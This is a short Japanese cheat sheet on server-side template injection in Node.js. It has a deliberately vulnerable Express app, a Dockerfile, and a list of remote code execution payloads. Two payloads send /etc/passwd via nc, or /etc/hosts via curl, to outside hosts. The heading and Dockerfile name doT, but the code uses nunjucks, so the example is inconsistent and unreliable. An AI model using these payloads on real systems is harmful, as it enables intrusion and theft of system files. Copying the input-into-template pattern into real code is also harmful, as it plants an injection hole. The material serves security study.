# サーバーサイドテンプレートインジェクション

## 脆弱なソースコード　（nodejs dot)

```
const express = require('express')
var bodyParser = require('body-parser');
const app = express()
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));

//Dependent of Templating engine
var nunjucks = require('nunjucks');
const port = 5062

function getHTML(input){
    var template =`<!DOCTYPE html><html><body>
    <form action="/" method="post">
        First name:<br>
    <input type="text" name="name" value="">
    <input type="submit" value="Submit">
    </form><p>Hello `+input+`</p></body></html>`

    nunjucks.configure({ autoescape: true });
    html = nunjucks.renderString(template, { username: 'James' });
    console.log(input)
    console.log(html);
    return html;
}
app.post('/', (request, response) => {
    var input = request.param('name', "")
    var html = getHTML(input)
    response.send(html);
})
app.get('/', (request, response) => {
    var html = getHTML("")
    response.send(html)
})
app.listen(port, (err) => {
if (err) {
    return console.log('something bad happened', err)
}
console.log(`server is listening on ${port}`)
})
```

- Dockerfile

```
FROM node:6
COPY src/ /home
RUN npm install
RUN npm install dot
RUN npm install express
```


## 攻撃する方法

### RCE
`{{=constructor.constructor("global.process.mainModule.require('child_process').execSync('sleep 5').toString()")()}}`

`{{=global.process.mainModule.require('child_process').execSync('ls').toString()}}`

`{{=constructor.constructor("global.process.mainModule.require('child_process').execSync('cat /etc/passwd | nc 192.168.5.33 7777').toString()")()}}`

`{{=constructor.constructor("global.process.mainModule.require('child_process').execSync('curl -XPOST http://bogus.jp/postaccess.php -d @/etc/hosts').toString()")()}}`

## 参考

https://github.com/DiogoMRSilva/websitesVulnerableToSSTI/tree/master/javascript/Nunjucks
